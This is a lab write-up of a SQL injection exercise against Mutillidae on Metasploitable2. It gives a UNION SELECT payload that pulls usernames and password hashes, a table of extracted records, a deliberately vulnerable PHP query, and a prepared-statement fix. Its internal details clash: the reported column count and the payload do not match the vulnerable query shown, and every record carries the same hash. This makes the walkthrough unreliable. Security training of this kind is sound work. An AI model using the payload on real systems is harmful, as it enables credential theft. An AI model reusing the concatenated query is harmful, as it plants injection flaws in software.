# SQL Injection (UNION SELECT) Assessment

**Analyst:** Yash Patel (`APSPL2652401`)  
**Target:** Mutillidae on Metasploitable2 VM (`192.168.56.4`)  

---

## 1. Objective & Scope

Demonstrate exploitation of an unparameterized SQL query inside a controlled lab environment (Mutillidae User Lookup) to enumerate database columns and extract credential records, followed by secure remediation using Prepared Statements.

---

## 2. Vulnerability Analysis & Exploitation

### Root Cause
The User Lookup endpoint concatenated raw HTTP `GET` parameter input directly into a SQL statement without parameterization or type enforcement.

### Step-by-Step Verification
1. **Error-Based Confirmation:** Submitting a single quote (`'`) in the User ID input produced a verbose MySQL syntax error, confirming injection.
2. **Column Count Enumeration:** Using `ORDER BY` probes established that the underlying query returned **3 columns**.
3. **`UNION SELECT` Payload:**
   ```sql
   -1 UNION SELECT 1, username, password FROM users --
   ```

### Extracted Test Database Records
| User ID | Username | Password (MD5 Hash) |
|---|---|---|
| `1` | `admin` | `5f4dcc3b5aa765d61d8327deb882cf99` (`password`) |
| `2` | `john` | `5f4dcc3b5aa765d61d8327deb882cf99` (`password`) |
| `3` | `greg` | `5f4dcc3b5aa765d61d8327deb882cf99` (`password`) |
| `4` | `paul` | `5f4dcc3b5aa765d61d8327deb882cf99` (`password`) |
| `5` | `jane` | `5f4dcc3b5aa765d61d8327deb882cf99` (`password`) |

---

## 3. Remediation (Prepared Statements)

### Vulnerable Pattern
```php
$user_input = $_GET['user_id'];
$query = "SELECT username, password FROM users WHERE id = '$user_input'";
```

### Secure Pattern (PDO Prepared Statement)
```php
$stmt = $pdo->prepare('SELECT username, password FROM users WHERE id = :id');
$stmt->execute(['id' => $_GET['user_id']]);
```
Parameterized queries strictly separate SQL syntax from user-supplied data, preventing query manipulation.
